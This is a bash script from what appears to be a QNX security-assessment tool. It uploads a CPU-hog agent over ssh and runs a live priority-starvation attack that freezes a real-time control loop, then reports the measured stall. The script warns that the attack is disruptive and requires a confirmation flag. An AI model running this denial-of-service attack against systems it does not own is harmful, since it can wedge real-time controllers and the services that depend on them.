#!/usr/bin/env bash
# Blast Radius — run the REAL priority-starvation attack on YOUR OWN QNX target.
#
# This is the live, measured freeze — not a simulation. It runs a SCHED_FIFO
# control-loop "victim" and then an unprivileged priority-63 CPU "hog" on the
# target you point it at, and reports the worst-case wake stall the victim saw,
# alone vs under attack.
#
#   *** DISRUPTIVE ***  Unlike `blastradius scan` (which is non-destructive), this
#   deliberately starves the target: on a stock image the freeze can wedge the
#   whole system, including its sshd, until it recovers or reboots. Only run it on
#   a target you own and can reboot — a QEMU dev VM or a lab board. Never on
#   production. You must pass --confirm to acknowledge this.
#
#   source $QNX/qnxsdp-env.sh
#   scripts/live-attack.sh --host 127.0.0.1 --port 2222 --confirm
#   scripts/live-attack.sh --host 10.0.0.5 --arch aarch64le --confirm
#
# Options:
#   --host H         target host/IP                 (required)
#   --port N         ssh port                        (default 22)
#   --user U         ssh user                        (default root)
#   --key F          ssh private key                 (default: agent/default key)
#   --arch A         QNX cpu for the agents          (default x86_64; e.g. aarch64le)
#   --victim-prio N  control-loop priority           (default 21 = QNX service band)
#   --hog-prio N     attacker priority               (default 63)
#   --remote-dir D   writable dir on target          (default /data/home/qnxuser)
#   --confirm        acknowledge this freezes the target   (required)
#
# SPDX-License-Identifier: Apache-2.0
set -euo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO="$(cd "$HERE/.." && pwd)"

HOST="" PORT=22 USER_=root KEY="" ARCH=x86_64
VP=21 HP=63 RDIR=/data/home/qnxuser CONFIRM=0
while [ $# -gt 0 ]; do
  case "$1" in
    --host) HOST=$2; shift 2;;
    --port) PORT=$2; shift 2;;
    --user) USER_=$2; shift 2;;
    --key) KEY=$2; shift 2;;
    --arch) ARCH=$2; shift 2;;
    --victim-prio) VP=$2; shift 2;;
    --hog-prio) HP=$2; shift 2;;
    --remote-dir) RDIR=$2; shift 2;;
    --confirm) CONFIRM=1; shift;;
    -h|--help) sed -n '2,33p' "$0"; exit 0;;
    *) echo "unknown option: $1" >&2; exit 2;;
  esac
done
[ -n "$HOST" ] || { echo "error: --host is required" >&2; exit 2; }
if [ "$CONFIRM" != 1 ]; then
  echo "refusing to run: this attack FREEZES the target (it starves the CPU)." >&2
  echo "re-run with --confirm, and only against a target you own and can reboot." >&2
  exit 2
fi

SSHO="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes"
SSHO="$SSHO -o ConnectTimeout=6 -o ServerAliveInterval=5 -o ServerAliveCountMax=3 -o LogLevel=ERROR"
KEYARG=(); [ -n "$KEY" ] && KEYARG=(-i "$KEY")
rsh() { ssh $SSHO "${KEYARG[@]}" -p "$PORT" "$USER_@$HOST" "$@"; }

if [ -t 1 ]; then B=$'\033[1m'; DIM=$'\033[2m'; RED=$'\033[31m'; GRN=$'\033[32m'; RST=$'\033[0m'
else B=""; DIM=""; RED=""; GRN=""; RST=""; fi

printf '%s\n  LIVE ATTACK on %s@%s:%s  (victim prio %s vs unprivileged hog prio %s)\n%s\n' \
  "$B" "$USER_" "$HOST" "$PORT" "$VP" "$HP" "$RST"

# 1) build the target agents for the chosen arch
echo "### building br-victim + br-hog for $ARCH"
make -C "$REPO/target/probes" ARCH="$ARCH" OUT="$REPO/target/probes" br-victim br-hog >/dev/null

# 2) upload the agents + the guest attack script
echo "### uploading agents to $RDIR on the target"
rsh "mkdir -p $RDIR"
scp $SSHO "${KEYARG[@]}" -P "$PORT" \
  "$REPO/target/probes/br-victim" "$REPO/target/probes/br-hog" "$REPO/scripts/attack.sh" \
  "$USER_@$HOST:$RDIR/" >/dev/null
rsh "chmod 755 $RDIR/br-victim $RDIR/br-hog $RDIR/attack.sh"

# 3) baseline: the control loop alone (safe, no hog)
echo "### baseline — control loop alone (safe)"
BASE=$(rsh "cd $RDIR && ./br-victim $VP 10 8 baseline" 2>/dev/null || true)
echo "  $BASE"

# 4) the attack: victim + unprivileged priority-$HP hog. The freeze can wedge sshd;
#    attack.sh traps SIGHUP and writes t.out to disk so we can read it afterwards.
echo "### attack — unprivileged priority-$HP hog starves the CPU (target may freeze)"
timeout 40 rsh "cd $RDIR && sh attack.sh $VP $HP $RDIR" >/dev/null 2>&1 || true
OUT=""
for i in $(seq 1 12); do
  OUT=$(rsh "test -f $RDIR/t.done && cat $RDIR/t.out 2>/dev/null" 2>/dev/null || true)
  case "$OUT" in *worst_gap=*) break;; esac
  sleep 2
done

echo
if [ -z "${OUT##*worst_gap=*}" ] && [ -n "$OUT" ]; then
  BW=$(printf '%s' "$BASE" | sed -n 's/.*worst_gap=\([0-9.]*\)ms.*/\1/p')
  AW=$(printf '%s' "$OUT"  | sed -n 's/.*worst_gap=\([0-9.]*\)ms.*/\1/p')
  printf '%s  RESULT  %s@%s%s\n' "$B" "$USER_" "$HOST" "$RST$B"
  printf '  worst wake stall, loop alone    %s%s ms%s\n' "$GRN" "${BW:-?}" "$RST$B"
  printf '  worst wake stall, under attack  %s%s ms%s\n' "$RED" "${AW:-?}" "$RST$B"
  if [ -n "$BW" ] && [ -n "$AW" ]; then
    X=$(awk "BEGIN{if($BW>0)printf \"%.0f\", $AW/$BW}")
    printf '  the unprivileged process stalled a priority-%s loop ~%sx longer%s\n' "$VP" "${X:-?}" "$RST"
  else printf '%s' "$RST"; fi
  echo
  echo "This is the gap Blast Radius scores. Run 'blastradius scan' to see which"
  echo "channel allows it, then 'blastradius harden' to generate the QNX fix."
else
  printf '%sThe freeze wedged the session before the result could be read back.%s\n' "$RED" "$RST"
  echo "That IS the attack working. Reboot the target and read the result off disk:"
  echo "    cat $RDIR/t.out      # the under-attack worst_gap, written before the freeze"
  echo "(On QEMU this is expected; see demo/run_all.sh for the reboot-and-read harness.)"
fi
